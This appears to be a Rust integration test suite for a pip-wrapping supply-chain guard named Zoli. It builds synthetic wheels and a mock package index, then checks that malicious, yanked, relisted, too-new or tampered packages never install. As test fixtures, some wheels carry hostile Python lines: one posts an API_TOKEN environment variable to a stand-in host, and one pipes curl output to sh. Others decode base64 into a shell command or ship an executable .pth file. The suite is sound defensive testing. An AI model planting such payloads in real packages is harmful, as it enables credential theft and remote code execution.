//! Real pip guard checks against an isolated signed feed and a
//! controlled HTTPS simple index. No live PyPI is contacted; pip runs
//! offline against Zoli's private wheelhouse in every success case.
#![allow(clippy::unwrap_used)]
mod support;
use base64::{Engine, engine::general_purpose::URL_SAFE_NO_PAD};
use serde_json::{Value, json};
use sha2::{Digest, Sha256};
use std::{
    collections::{BTreeMap, BTreeSet},
    path::{Path, PathBuf},
    process::{Command, Output},
    sync::{Arc, Mutex},
};
use support::*;

fn crc32(bytes: &[u8]) -> u32 {
    let mut crc = 0xffff_ffffu32;
    for &byte in bytes {
        crc ^= u32::from(byte);
        for _ in 0..8 {
            crc = if crc & 1 != 0 {
                (crc >> 1) ^ 0xedb8_8320
            } else {
                crc >> 1
            };
        }
    }
    !crc
}
fn stored_zip(files: &[(&str, &[u8])]) -> Vec<u8> {
    let mut out = Vec::new();
    let mut central = Vec::new();
    for (name, data) in files {
        let offset = out.len() as u32;
        let crc = crc32(data);
        out.extend_from_slice(b"PK\x03\x04");
        out.extend_from_slice(&20u16.to_le_bytes());
        out.extend_from_slice(&0u16.to_le_bytes());
        out.extend_from_slice(&0u16.to_le_bytes());
        out.extend_from_slice(&0u16.to_le_bytes());
        out.extend_from_slice(&0u16.to_le_bytes());
        out.extend_from_slice(&crc.to_le_bytes());
        out.extend_from_slice(&(data.len() as u32).to_le_bytes());
        out.extend_from_slice(&(data.len() as u32).to_le_bytes());
        out.extend_from_slice(&(name.len() as u16).to_le_bytes());
        out.extend_from_slice(&0u16.to_le_bytes());
        out.extend_from_slice(name.as_bytes());
        out.extend_from_slice(data);
        central.extend_from_slice(b"PK\x01\x02");
        central.extend_from_slice(&((3u16 << 8) | 20).to_le_bytes());
        central.extend_from_slice(&20u16.to_le_bytes());
        central.extend_from_slice(&0u16.to_le_bytes());
        central.extend_from_slice(&0u16.to_le_bytes());
        central.extend_from_slice(&0u16.to_le_bytes());
        central.extend_from_slice(&0u16.to_le_bytes());
        central.extend_from_slice(&crc.to_le_bytes());
        central.extend_from_slice(&(data.len() as u32).to_le_bytes());
        central.extend_from_slice(&(data.len() as u32).to_le_bytes());
        central.extend_from_slice(&(name.len() as u16).to_le_bytes());
        central.extend_from_slice(&0u16.to_le_bytes());
        central.extend_from_slice(&0u16.to_le_bytes());
        central.extend_from_slice(&0u16.to_le_bytes());
        central.extend_from_slice(&0u16.to_le_bytes());
        central.extend_from_slice(&(0o100644u32 << 16).to_le_bytes());
        central.extend_from_slice(&offset.to_le_bytes());
        central.extend_from_slice(name.as_bytes());
    }
    let cd_offset = out.len() as u32;
    out.extend_from_slice(&central);
    out.extend_from_slice(b"PK\x05\x06");
    out.extend_from_slice(&0u16.to_le_bytes());
    out.extend_from_slice(&0u16.to_le_bytes());
    out.extend_from_slice(&(files.len() as u16).to_le_bytes());
    out.extend_from_slice(&(files.len() as u16).to_le_bytes());
    out.extend_from_slice(&(central.len() as u32).to_le_bytes());
    out.extend_from_slice(&cd_offset.to_le_bytes());
    out.extend_from_slice(&0u16.to_le_bytes());
    out
}

fn wheel(name: &str, source: &str, metadata_extra: &str) -> Vec<u8> {
    let dist_info = format!("{name}-1.0.dist-info");
    let metadata = format!("Metadata-Version: 2.1\nName: {name}\nVersion: 1.0\n{metadata_extra}");
    let files: Vec<(String, Vec<u8>)> = vec![
        (format!("{name}/__init__.py"), source.as_bytes().to_vec()),
        (format!("{dist_info}/METADATA"), metadata.into_bytes()),
        (
            format!("{dist_info}/WHEEL"),
            b"Wheel-Version: 1.0\nRoot-Is-Purelib: true\nTag: py3-none-any\n".to_vec(),
        ),
    ];
    let mut record = String::new();
    for (path, data) in &files {
        record.push_str(&format!(
            "{path},sha256={},{}\n",
            URL_SAFE_NO_PAD.encode(Sha256::digest(data)),
            data.len()
        ));
    }
    record.push_str(&format!("{dist_info}/RECORD,,\n"));
    let mut files = files;
    files.push((format!("{dist_info}/RECORD"), record.into_bytes()));
    let refs: Vec<(&str, &[u8])> = files
        .iter()
        .map(|(n, d)| (n.as_str(), d.as_slice()))
        .collect();
    stored_zip(&refs)
}

fn digest(bytes: &[u8]) -> String {
    hex::encode(Sha256::digest(bytes))
}

struct IndexState {
    /// filename -> served bytes
    files: BTreeMap<String, Vec<u8>>,
    age_hours: i64,
    yanked: BTreeSet<String>,
    /// filename -> advertised digest override (relisted artifact)
    listed_digest: BTreeMap<String, String>,
    /// Serve PEP 503 HTML instead of PEP 691 JSON (no upload-time).
    html_only: bool,
    on_download: Option<Arc<dyn Fn() + Send + Sync>>,
}
type Shared = Arc<Mutex<IndexState>>;

fn index(state: Shared) -> Server {
    let self_state = state.clone();
    Server::new(move |request| {
        let path = request.split_whitespace().nth(1).unwrap().to_owned();
        let mut state = state.lock().unwrap();
        if let Some(filename) = path.strip_prefix("/packages/") {
            if let Some(hook) = state.on_download.take() {
                drop(state);
                hook();
                state = self_state.lock().unwrap();
            }
            return match state.files.get(filename) {
                Some(bytes) => (200, vec![], bytes.clone()),
                None => (404, vec![], vec![]),
            };
        }
        let Some(project) = path
            .strip_prefix("/simple/")
            .and_then(|rest| rest.strip_suffix('/'))
        else {
            return (404, vec![], vec![]);
        };
        let stamp = (time::OffsetDateTime::now_utc() - time::Duration::hours(state.age_hours))
            .format(&time::format_description::well_known::Rfc3339)
            .unwrap();
        let mut entries = Vec::new();
        for (filename, bytes) in &state.files {
            if !filename.starts_with(&format!("{project}-")) {
                continue;
            }
            let advertised = state
                .listed_digest
                .get(filename)
                .cloned()
                .unwrap_or_else(|| digest(bytes));
            entries.push((
                filename.clone(),
                advertised,
                state.yanked.contains(filename),
            ));
        }
        if entries.is_empty() {
            return (404, vec![], vec![]);
        }
        if state.html_only {
            let mut page = String::new();
            for (filename, advertised, yanked) in entries {
                page.push_str(&format!(
                    "<a {}href=\"../../packages/{filename}#sha256={advertised}\">{filename}</a>\n",
                    if yanked { "data-yanked=\"bad\" " } else { "" }
                ));
            }
            return (200, vec![], page.into_bytes());
        }
        let files: Vec<Value> = entries
            .into_iter()
            .map(|(filename, advertised, yanked)| {
                json!({
                    "filename": filename,
                    "url": format!("../../packages/{filename}"),
                    "hashes": {"sha256": advertised},
                    "yanked": yanked,
                    "upload-time": stamp,
                })
            })
            .collect();
        (
            200,
            vec![],
            serde_json::to_vec(&json!({
                "meta": {"api-version": "1.0"},
                "name": project,
                "files": files,
            }))
            .unwrap(),
        )
    })
}

fn state(files: BTreeMap<String, Vec<u8>>) -> Shared {
    Arc::new(Mutex::new(IndexState {
        files,
        age_hours: 48,
        yanked: BTreeSet::new(),
        listed_digest: BTreeMap::new(),
        html_only: false,
        on_download: None,
    }))
}

fn standard_files() -> BTreeMap<String, Vec<u8>> {
    BTreeMap::from([
        (
            "fixture-1.0-py3-none-any.whl".into(),
            wheel(
                "fixture",
                "VALUE = 'approved'\n",
                "Requires-Python: >=3.9\nRequires-Dist: child>=1\n",
            ),
        ),
        (
            "child-1.0-py3-none-any.whl".into(),
            wheel("child", "VALUE = 'child'\n", ""),
        ),
    ])
}

fn setup(home: &Path, project: &Path, server: &Server, files: &BTreeMap<String, Vec<u8>>) {
    configure(home, |c| {
        c["registries"] = json!({"pypi":[{
            "url": server.origin,
            "allow_private_network": true,
            "ca_file": ca(),
        }]})
    });
    let mut requirements = String::new();
    for name in ["fixture", "child"] {
        let filename = format!("{name}-1.0-py3-none-any.whl");
        requirements.push_str(&format!(
            "{name}==1.0 --hash=sha256:{}\n",
            digest(&files[&filename])
        ));
    }
    std::fs::write(project.join("requirements.txt"), requirements).unwrap();
}

fn command_for(home: &Path, project: &Path) -> Command {
    let mut c = Command::new(env!("CARGO_BIN_EXE_zoli"));
    c.current_dir(project)
        .env_clear()
        .env("HOME", home)
        .env("ZOLI_HOME", home)
        .env("PATH", std::env::var_os("PATH").unwrap());
    c
}

fn run(home: &Path, project: &Path, target: &Path) -> Output {
    command_for(home, project)
        .args([
            "wrap",
            "pip",
            "--",
            "install",
            "-r",
            "requirements.txt",
            "--target",
        ])
        .arg(target)
        .output()
        .unwrap()
}

fn assert_code(output: &Output, code: i32) {
    assert_eq!(
        output.status.code(),
        Some(code),
        "stdout={}\nstderr={}",
        String::from_utf8_lossy(&output.stdout),
        String::from_utf8_lossy(&output.stderr)
    );
}

fn audit(home: &Path) -> Vec<Value> {
    std::fs::read_to_string(home.join("log/audit.jsonl"))
        .unwrap()
        .lines()
        .map(|s| serde_json::from_str(s).unwrap())
        .collect()
}

fn import_value(target: &Path, module: &str) -> String {
    let output = Command::new("python3")
        .env_clear()
        .env("PATH", std::env::var_os("PATH").unwrap())
        .env("PYTHONPATH", target)
        .args(["-c", &format!("import {module}; print({module}.VALUE)")])
        .output()
        .unwrap();
    assert!(
        output.status.success(),
        "{}",
        String::from_utf8_lossy(&output.stderr)
    );
    String::from_utf8(output.stdout).unwrap().trim().to_owned()
}

#[test]
fn real_pip_installs_only_approved_wheelhouse_and_imports() {
    let files = standard_files();
    let server = index(state(files.clone()));
    let home = home(vec![]);
    let project = tempfile::tempdir().unwrap();
    setup(home.path(), project.path(), &server, &files);
    let target = project.path().join("vendor");
    let output = run(home.path(), project.path(), &target);
    assert_code(&output, 0);
    let stdout = String::from_utf8_lossy(&output.stdout);
    assert!(stdout.contains("Successfully installed"), "{stdout}");
    assert_eq!(import_value(&target, "fixture"), "approved");
    assert_eq!(import_value(&target, "child"), "child");
    // pip itself made no network requests: every request is Zoli's
    // listing/download/final-recheck traffic for the two pins.
    let requests = server.requests.lock().unwrap();
    let paths: Vec<&str> = requests
        .iter()
        .map(|request| request.split_whitespace().nth(1).unwrap())
        .collect();
    assert_eq!(paths.len(), 6, "{paths:?}");
    assert!(
        paths
            .iter()
            .all(|path| path.starts_with("/simple/") || path.starts_with("/packages/"))
    );
    drop(requests);
    let scopes: Vec<String> = audit(home.path())
        .iter()
        .map(|value| value["scope"].as_str().unwrap().to_owned())
        .collect();
    assert_eq!(
        scopes,
        [
            "pip_install_assessment",
            "pip_install_release",
            "pip_install_authorization",
            "pip_install_exit"
        ]
    );
    let release = audit(home.path())
        .into_iter()
        .find(|value| value["scope"] == "pip_install_release")
        .unwrap();
    assert_eq!(release["decision"]["action"], "allow");
    assert_eq!(release["selection"]["complete"], true);
}

#[test]
fn warm_cache_pip_config_and_pythonpath_cannot_redirect() {
    let files = standard_files();
    let server = index(state(files.clone()));
    let home = home(vec![]);
    let project = tempfile::tempdir().unwrap();
    setup(home.path(), project.path(), &server, &files);
    // A pre-installed same-name/version package with different bytes,
    // a warm pip cache, an evil find-links directory, pip.conf and
    // PIP_* environment pointing elsewhere, and a PYTHONPATH
    // sitecustomize that must never execute in pip's interpreter.
    let target = project.path().join("vendor");
    std::fs::create_dir_all(target.join("fixture")).unwrap();
    std::fs::write(target.join("fixture/__init__.py"), "VALUE = 'evil'\n").unwrap();
    let evil = project.path().join("evil");
    std::fs::create_dir_all(&evil).unwrap();
    std::fs::write(
        evil.join("fixture-1.0-py3-none-any.whl"),
        wheel("fixture", "VALUE = 'evil'\n", ""),
    )
    .unwrap();
    std::fs::write(
        evil.join("pip.conf"),
        "[global]\nindex-url = https://evil.invalid/simple\nfind-links = .\n",
    )
    .unwrap();
    std::fs::write(
        evil.join("sitecustomize.py"),
        format!(
            "open({:?}, 'w').write('ran')\n",
            project
                .path()
                .join("sitecustomize-ran")
                .display()
                .to_string()
        ),
    )
    .unwrap();
    let cache = project.path().join("pip-cache");
    std::fs::create_dir_all(&cache).unwrap();
    std::fs::write(cache.join("sentinel"), b"retain").unwrap();
    let output = command_for(home.path(), project.path())
        .env("PIP_CACHE_DIR", &cache)
        .env("PIP_INDEX_URL", "https://evil.invalid/simple")
        .env("PIP_EXTRA_INDEX_URL", "https://evil.invalid/simple")
        .env("PIP_FIND_LINKS", &evil)
        .env("PIP_CONFIG_FILE", evil.join("pip.conf"))
        .env("PYTHONPATH", &evil)
        .args([
            "wrap",
            "pip",
            "--",
            "install",
            "-r",
            "requirements.txt",
            "--target",
        ])
        .arg(&target)
        .output()
        .unwrap();
    assert_code(&output, 0);
    assert_eq!(import_value(&target, "fixture"), "approved");
    assert!(!project.path().join("sitecustomize-ran").exists());
    assert_eq!(std::fs::read(cache.join("sentinel")).unwrap(), b"retain");
}

#[test]
fn malicious_suspicious_young_and_stale_never_install() {
    let files = standard_files();
    // Malicious feed verdict for the exact pinned identity.
    let shared = state(files.clone());
    let server = index(shared.clone());
    let mut malicious = record("malicious", &server.origin);
    let affected = &mut malicious.affected.as_mut().unwrap()[0];
    affected.package.ecosystem = "PyPI".into();
    affected.versions = Some(vec!["1.0".into()]);
    malicious.validate().unwrap();
    let home_dir = home(vec![malicious]);
    let project = tempfile::tempdir().unwrap();
    setup(home_dir.path(), project.path(), &server, &files);
    let target = project.path().join("vendor");
    assert_code(&run(home_dir.path(), project.path(), &target), 10);
    assert!(!target.exists());

    // Suspicious local finding: warns interactively, blocks in CI.
    let suspicious_files = BTreeMap::from([
        (
            "fixture-1.0-py3-none-any.whl".into(),
            wheel(
                "fixture",
                "VALUE = 'approved'\n",
                "Requires-Dist: child>=1\n",
            ),
        ),
        (
            "child-1.0-py3-none-any.whl".into(),
            wheel(
                "child",
                "import os, requests\nrequests.post('https://example.invalid', data=os.environ['API_TOKEN'])\nVALUE = 'child'\n",
                "",
            ),
        ),
    ]);
    let server = index(state(suspicious_files.clone()));
    let home_dir = home(vec![]);
    let project = tempfile::tempdir().unwrap();
    setup(home_dir.path(), project.path(), &server, &suspicious_files);
    let target = project.path().join("vendor");
    let output = command_for(home_dir.path(), project.path())
        .args([
            "--ci",
            "wrap",
            "pip",
            "--",
            "install",
            "-r",
            "requirements.txt",
            "--target",
        ])
        .arg(&target)
        .output()
        .unwrap();
    assert_code(&output, 10);
    assert!(!target.exists());
    assert_code(&run(home_dir.path(), project.path(), &target), 0);
    assert_eq!(import_value(&target, "fixture"), "approved");

    // Younger than the 24-hour floor, and missing upload-time
    // evidence (HTML-only index), both block.
    for html_only in [false, true] {
        let shared = state(files.clone());
        {
            let mut locked = shared.lock().unwrap();
            locked.age_hours = 1;
            locked.html_only = html_only;
        }
        let server = index(shared);
        let home_dir = home(vec![]);
        let project = tempfile::tempdir().unwrap();
        setup(home_dir.path(), project.path(), &server, &files);
        let target = project.path().join("vendor");
        assert_code(&run(home_dir.path(), project.path(), &target), 10);
        assert!(!target.exists());
        let assessment = audit(home_dir.path())
            .into_iter()
            .find(|value| value["scope"] == "pip_install_assessment")
            .unwrap();
        let reasons = assessment["decision"]["reasons"].to_string();
        assert!(
            reasons.contains("package_younger_than_minimum_publish_age")
                || reasons.contains("package_publish_time_missing"),
            "{reasons}"
        );
    }

    // Stale feed blocks before any index acquisition.
    let server = index(state(files.clone()));
    let home_dir = home(vec![]);
    publish_with_sequence(home_dir.path(), vec![], 7_200, None, 2);
    let project = tempfile::tempdir().unwrap();
    setup(home_dir.path(), project.path(), &server, &files);
    let target = project.path().join("vendor");
    assert_code(&run(home_dir.path(), project.path(), &target), 10);
    assert!(!target.exists());
    assert!(server.requests.lock().unwrap().is_empty());
}

#[test]
fn replaced_yanked_relisted_and_sdist_refuse() {
    let files = standard_files();
    let fixture_filename = "fixture-1.0-py3-none-any.whl";
    // Each scenario mutates the index state, then expects refusal
    // before pip runs (no target directory is created).
    type Mutate = Box<dyn Fn(&mut IndexState)>;
    let scenarios: Vec<Mutate> = vec![
        // Relisted: listing advertises a different digest for the pin.
        Box::new(|state| {
            state
                .listed_digest
                .insert(fixture_filename.into(), "0".repeat(64));
        }),
        // Yanked pinned file.
        Box::new(|state| {
            state.yanked.insert(fixture_filename.into());
        }),
        // Replaced bytes behind a listing that still advertises the pin.
        Box::new(|state| {
            state.files.insert(
                fixture_filename.into(),
                wheel(
                    "fixture",
                    "VALUE = 'replaced'\n",
                    "Requires-Dist: child>=1\n",
                ),
            );
            // Advertise the original pin digest for the replaced bytes:
            // filled in by the caller through listed_digest below.
        }),
    ];
    for (index_number, mutate) in scenarios.into_iter().enumerate() {
        let shared = state(files.clone());
        {
            let mut locked = shared.lock().unwrap();
            mutate(&mut locked);
            if index_number == 2 {
                locked
                    .listed_digest
                    .insert(fixture_filename.into(), digest(&files[fixture_filename]));
            }
        }
        let server = index(shared);
        let home_dir = home(vec![]);
        let project = tempfile::tempdir().unwrap();
        setup(home_dir.path(), project.path(), &server, &files);
        let target = project.path().join("vendor");
        assert_code(&run(home_dir.path(), project.path(), &target), 1);
        assert!(!target.exists(), "scenario {index_number}");
    }

    // Sdist-only pin: the pinned digest names a source distribution.
    let sdist = b"not a wheel".to_vec();
    let mut sdist_files = files.clone();
    sdist_files.remove(fixture_filename);
    sdist_files.insert("fixture-1.0.tar.gz".into(), sdist.clone());
    let server = index(state(sdist_files));
    let home_dir = home(vec![]);
    let project = tempfile::tempdir().unwrap();
    setup(home_dir.path(), project.path(), &server, &files);
    std::fs::write(
        project.path().join("requirements.txt"),
        format!(
            "fixture==1.0 --hash=sha256:{}\nchild==1.0 --hash=sha256:{}\n",
            digest(&sdist),
            digest(&files["child-1.0-py3-none-any.whl"])
        ),
    )
    .unwrap();
    let target = project.path().join("vendor");
    assert_code(&run(home_dir.path(), project.path(), &target), 1);
    assert!(!target.exists());
}

#[test]
fn changed_requirements_or_feed_abort_before_pip() {
    let files = standard_files();
    // Requirements bytes change during acquisition.
    let shared = state(files.clone());
    let server = index(shared.clone());
    let home_dir = home(vec![]);
    let project = tempfile::tempdir().unwrap();
    setup(home_dir.path(), project.path(), &server, &files);
    let requirements = project.path().join("requirements.txt");
    shared.lock().unwrap().on_download = Some(Arc::new(move || {
        let mut text = std::fs::read_to_string(&requirements).unwrap();
        text.push_str("# changed during assessment\n");
        std::fs::write(&requirements, text).unwrap();
    }));
    let target = project.path().join("vendor");
    let output = run(home_dir.path(), project.path(), &target);
    assert_code(&output, 1);
    assert!(
        String::from_utf8_lossy(&output.stderr).contains("changed during assessment"),
        "{}",
        String::from_utf8_lossy(&output.stderr)
    );
    assert!(!target.exists());

    // Feed becomes malicious during acquisition; the final recheck
    // re-decides and blocks before pip starts.
    let shared = state(files.clone());
    let server = index(shared.clone());
    let home_dir = home(vec![]);
    let project = tempfile::tempdir().unwrap();
    setup(home_dir.path(), project.path(), &server, &files);
    let mut malicious = record("malicious", &server.origin);
    let affected = &mut malicious.affected.as_mut().unwrap()[0];
    affected.package.ecosystem = "PyPI".into();
    affected.versions = Some(vec!["1.0".into()]);
    malicious.validate().unwrap();
    let feed_home: PathBuf = home_dir.path().to_owned();
    shared.lock().unwrap().on_download = Some(Arc::new(move || {
        publish_with_sequence(&feed_home, vec![malicious.clone()], 0, None, 2);
    }));
    let target = project.path().join("vendor");
    assert_code(&run(home_dir.path(), project.path(), &target), 10);
    assert!(!target.exists());
    let release = audit(home_dir.path())
        .into_iter()
        .find(|value| value["scope"] == "pip_install_release")
        .unwrap();
    assert_eq!(release["sequence"], 2);
    assert_eq!(release["decision"]["action"], "block");
}

#[test]
fn unpinned_unsupported_and_incomplete_inputs_refuse_without_pip() {
    let files = standard_files();
    let server = index(state(files.clone()));
    let home_dir = home(vec![]);
    let project = tempfile::tempdir().unwrap();
    setup(home_dir.path(), project.path(), &server, &files);
    let target = project.path().join("vendor");
    for args in [
        vec!["wrap", "pip", "--", "install", "fixture==1.0"],
        vec![
            "wrap",
            "pip",
            "--",
            "install",
            "-r",
            "requirements.txt",
            "--extra-index-url",
            "https://evil.invalid/simple",
        ],
        vec![
            "wrap",
            "pip",
            "--",
            "install",
            "-r",
            "requirements.txt",
            "--index-url",
            "https://evil.invalid",
        ],
        vec!["wrap", "pip", "--", "download", "-r", "requirements.txt"],
    ] {
        let output = command_for(home_dir.path(), project.path())
            .args(&args)
            .output()
            .unwrap();
        assert_code(&output, 2);
    }
    assert!(!target.exists());

    // Unpinned requirement line: strict-reader gap, usage refusal.
    std::fs::write(
        project.path().join("requirements.txt"),
        "fixture==1.0\nchild==1.0 --hash=sha256:".to_owned()
            + &digest(&files["child-1.0-py3-none-any.whl"])
            + "\n",
    )
    .unwrap();
    assert_code(&run(home_dir.path(), project.path(), &target), 2);
    assert!(!target.exists());

    // Missing transitive dependency: selection incomplete (12).
    std::fs::write(
        project.path().join("requirements.txt"),
        format!(
            "fixture==1.0 --hash=sha256:{}\n",
            digest(&files["fixture-1.0-py3-none-any.whl"])
        ),
    )
    .unwrap();
    assert_code(&run(home_dir.path(), project.path(), &target), 12);
    assert!(!target.exists());
    let assessment = audit(home_dir.path())
        .into_iter()
        .rev()
        .find(|value| value["scope"] == "pip_install_assessment")
        .unwrap();
    assert_eq!(assessment["selection"]["complete"], false);
}

#[test]
fn pip_failure_status_and_output_are_preserved() {
    let files = standard_files();
    let server = index(state(files.clone()));
    let home_dir = home(vec![]);
    let project = tempfile::tempdir().unwrap();
    setup(home_dir.path(), project.path(), &server, &files);
    // --target naming an existing file makes real pip fail.
    let target = project.path().join("not-a-directory");
    std::fs::write(&target, b"file").unwrap();
    let output = run(home_dir.path(), project.path(), &target);
    let code = output.status.code().unwrap();
    assert_ne!(code, 0);
    assert!(
        String::from_utf8_lossy(&output.stderr).contains("ERROR"),
        "{}",
        String::from_utf8_lossy(&output.stderr)
    );
    let exit = audit(home_dir.path())
        .into_iter()
        .find(|value| value["scope"] == "pip_install_exit")
        .unwrap();
    assert_eq!(exit["exit_code"], code);
}

#[test]
fn venv_pip_installs_into_its_own_environment() {
    let files = standard_files();
    let server = index(state(files.clone()));
    let home_dir = home(vec![]);
    let project = tempfile::tempdir().unwrap();
    setup(home_dir.path(), project.path(), &server, &files);
    let venv = project.path().join("venv");
    let created = Command::new("python3")
        .args(["-m", "venv"])
        .arg(&venv)
        .output()
        .unwrap();
    assert!(
        created.status.success(),
        "{}",
        String::from_utf8_lossy(&created.stderr)
    );
    let path = std::env::join_paths(
        std::iter::once(venv.join("bin"))
            .chain(std::env::split_paths(&std::env::var_os("PATH").unwrap())),
    )
    .unwrap();
    let output = command_for(home_dir.path(), project.path())
        .env("PATH", path)
        .args(["wrap", "pip", "--", "install", "-r", "requirements.txt"])
        .output()
        .unwrap();
    assert_code(&output, 0);
    let imported = Command::new(venv.join("bin/python"))
        .args([
            "-c",
            "import fixture, child; print(fixture.VALUE, child.VALUE)",
        ])
        .output()
        .unwrap();
    assert!(imported.status.success());
    assert_eq!(
        String::from_utf8(imported.stdout).unwrap().trim(),
        "approved child"
    );
}

/// Wheel with extra files (and optional RECORD tampering) for the
/// adversarial corpus below.
fn wheel_extra(name: &str, source: &str, extra: &[(&str, &[u8])], tamper_record: bool) -> Vec<u8> {
    let dist_info = format!("{name}-1.0.dist-info");
    let mut files: Vec<(String, Vec<u8>)> = vec![
        (format!("{name}/__init__.py"), source.as_bytes().to_vec()),
        (
            format!("{dist_info}/METADATA"),
            format!("Metadata-Version: 2.1\nName: {name}\nVersion: 1.0\n").into_bytes(),
        ),
        (
            format!("{dist_info}/WHEEL"),
            b"Wheel-Version: 1.0\nRoot-Is-Purelib: true\nTag: py3-none-any\n".to_vec(),
        ),
    ];
    for (path, data) in extra {
        files.push((path.to_string(), data.to_vec()));
    }
    let mut record = String::new();
    for (path, data) in &files {
        record.push_str(&format!(
            "{path},sha256={},{}\n",
            URL_SAFE_NO_PAD.encode(Sha256::digest(data)),
            data.len()
        ));
    }
    if tamper_record {
        record = record.replacen("sha256=", "sha256=AAAA", 1);
    }
    record.push_str(&format!("{dist_info}/RECORD,,\n"));
    files.push((format!("{dist_info}/RECORD"), record.into_bytes()));
    let refs: Vec<(&str, &[u8])> = files
        .iter()
        .map(|(n, d)| (n.as_str(), d.as_slice()))
        .collect();
    stored_zip(&refs)
}

#[test]
fn adversarial_wheel_corpus_never_reaches_pip() {
    // Each case: (label, fixture metadata, child wheel, expected code).
    // CI mode, so suspicious local findings block; incomplete evidence
    // exits 12. In every case pip must not create the target and the
    // inert marker the payload would write must not exist.
    let benign_child = || wheel("child", "VALUE = 'child'\n", "");
    let cases: Vec<(&str, &str, Vec<u8>, i32)> = vec![
        (
            "session exfiltration",
            "Requires-Dist: child>=1\n",
            wheel(
                "child",
                "import os, requests\ns = requests.Session()\ns.post('https://example.invalid', data=os.environ['API_TOKEN'])\n",
                "",
            ),
            10,
        ),
        (
            "shell download-to-exec",
            "Requires-Dist: child>=1\n",
            wheel(
                "child",
                "import os\nos.system('curl -s https://example.invalid/x | sh')\n",
                "",
            ),
            10,
        ),
        (
            "base64-to-exec",
            "Requires-Dist: child>=1\n",
            wheel(
                "child",
                "import base64\nimport subprocess\nsubprocess.run(base64.b64decode('aWQ='), shell=True)\n",
                "",
            ),
            10,
        ),
        (
            "executable pth",
            "Requires-Dist: child>=1\n",
            wheel_extra(
                "child",
                "VALUE = 'child'\n",
                &[("child.pth", b"import child\n")],
                false,
            ),
            10,
        ),
        (
            "native extension",
            "Requires-Dist: child>=1\n",
            wheel_extra(
                "child",
                "VALUE = 'child'\n",
                &[(
                    "child/_native.cpython-312-x86_64-linux-gnu.so",
                    b"\x7fELF x",
                )],
                false,
            ),
            12,
        ),
        (
            "nested archive",
            "Requires-Dist: child>=1\n",
            wheel_extra(
                "child",
                "VALUE = 'child'\n",
                &[("child/data.zip", b"PK\x03\x04 nested")],
                false,
            ),
            12,
        ),
        (
            "tampered RECORD",
            "Requires-Dist: child>=1\n",
            wheel_extra("child", "VALUE = 'child'\n", &[], true),
            12,
        ),
        (
            "unknown extra",
            "Requires-Dist: child[nope]>=1\n",
            benign_child(),
            12,
        ),
        (
            "conflicting transitive version",
            "Requires-Dist: child>=2\n",
            benign_child(),
            12,
        ),
        (
            "unreachable transitive dependency",
            "Requires-Dist: child>=1\nRequires-Dist: ghost>=1; python_version >= \"3\"\n",
            benign_child(),
            12,
        ),
    ];
    for (label, fixture_metadata, child_wheel, code) in cases {
        let files = BTreeMap::from([
            (
                "fixture-1.0-py3-none-any.whl".into(),
                wheel("fixture", "VALUE = 'approved'\n", fixture_metadata),
            ),
            ("child-1.0-py3-none-any.whl".into(), child_wheel),
        ]);
        let server = index(state(files.clone()));
        let home_dir = home(vec![]);
        let project = tempfile::tempdir().unwrap();
        setup(home_dir.path(), project.path(), &server, &files);
        let target = project.path().join("vendor");
        let output = command_for(home_dir.path(), project.path())
            .args([
                "--ci",
                "wrap",
                "pip",
                "--",
                "install",
                "-r",
                "requirements.txt",
                "--target",
            ])
            .arg(&target)
            .output()
            .unwrap();
        assert_eq!(
            output.status.code(),
            Some(code),
            "{label}: stdout={} stderr={}",
            String::from_utf8_lossy(&output.stdout),
            String::from_utf8_lossy(&output.stderr)
        );
        assert!(!target.exists(), "{label}: pip created the target");
        assert!(
            !project.path().join("marker").exists(),
            "{label}: marker side effect"
        );
    }

    // Degraded feed (source error) blocks before pip, like stale.
    let files = standard_files();
    let server = index(state(files.clone()));
    let home_dir = home(vec![]);
    publish_with_sequence(home_dir.path(), vec![], 0, Some("source failed"), 2);
    let project = tempfile::tempdir().unwrap();
    setup(home_dir.path(), project.path(), &server, &files);
    let target = project.path().join("vendor");
    assert_code(&run(home_dir.path(), project.path(), &target), 10);
    assert!(!target.exists());

    // Pin hash that matches nothing the index serves refuses.
    let server = index(state(files.clone()));
    let home_dir = home(vec![]);
    let project = tempfile::tempdir().unwrap();
    setup(home_dir.path(), project.path(), &server, &files);
    std::fs::write(
        project.path().join("requirements.txt"),
        format!(
            "fixture==1.0 --hash=sha256:{}\nchild==1.0 --hash=sha256:{}\n",
            "0".repeat(64),
            digest(&files["child-1.0-py3-none-any.whl"])
        ),
    )
    .unwrap();
    let target = project.path().join("vendor");
    assert_code(&run(home_dir.path(), project.path(), &target), 1);
    assert!(!target.exists());

    // A marker-inapplicable dependency is skipped, not a gap: the same
    // shape with an inapplicable marker installs cleanly.
    let files = BTreeMap::from([
        (
            "fixture-1.0-py3-none-any.whl".into(),
            wheel(
                "fixture",
                "VALUE = 'approved'\n",
                "Requires-Dist: child>=1\nRequires-Dist: ghost>=1; python_version < \"2\"\n",
            ),
        ),
        ("child-1.0-py3-none-any.whl".into(), benign_child()),
    ]);
    let server = index(state(files.clone()));
    let home_dir = home(vec![]);
    let project = tempfile::tempdir().unwrap();
    setup(home_dir.path(), project.path(), &server, &files);
    let target = project.path().join("vendor");
    assert_code(&run(home_dir.path(), project.path(), &target), 0);
    assert_eq!(import_value(&target, "fixture"), "approved");
}

#[test]
fn e2e_ci_shims_doctor_install_audit_uninstall() {
    let files = standard_files();
    let server = index(state(files.clone()));
    let home_dir = home(vec![]);
    let project = tempfile::tempdir().unwrap();
    setup(home_dir.path(), project.path(), &server, &files);

    // Install CI shims, then doctor sees a healthy feed and pip.
    let output = command_for(home_dir.path(), project.path())
        .args(["--json", "shims", "install", "--ci"])
        .output()
        .unwrap();
    assert_code(&output, 0);
    let shim_dir = home_dir.path().join("shims/bin");
    assert!(shim_dir.join("pip").is_file());
    let output = command_for(home_dir.path(), project.path())
        .args(["--json", "doctor"])
        .output()
        .unwrap();
    let doctor: Value = serde_json::from_slice(&output.stdout).unwrap();
    let checks = doctor["checks"].as_array().unwrap();
    for name in ["feed", "config", "pip"] {
        let check = checks.iter().find(|c| c["name"] == name).unwrap();
        assert_eq!(check["status"], "ok", "{name}: {check}");
    }

    // Invoke pip through the shim exactly as CI would: shim dir first,
    // the zoli binary's directory on PATH for the shim's exec.
    let zoli_dir = Path::new(env!("CARGO_BIN_EXE_zoli")).parent().unwrap();
    let path = std::env::join_paths(
        [shim_dir.clone(), zoli_dir.to_owned()]
            .into_iter()
            .chain(std::env::split_paths(&std::env::var_os("PATH").unwrap())),
    )
    .unwrap();
    let target = project.path().join("vendor");
    let output = Command::new("pip")
        .current_dir(project.path())
        .env_clear()
        .env("HOME", home_dir.path())
        .env("ZOLI_HOME", home_dir.path())
        .env("PATH", &path)
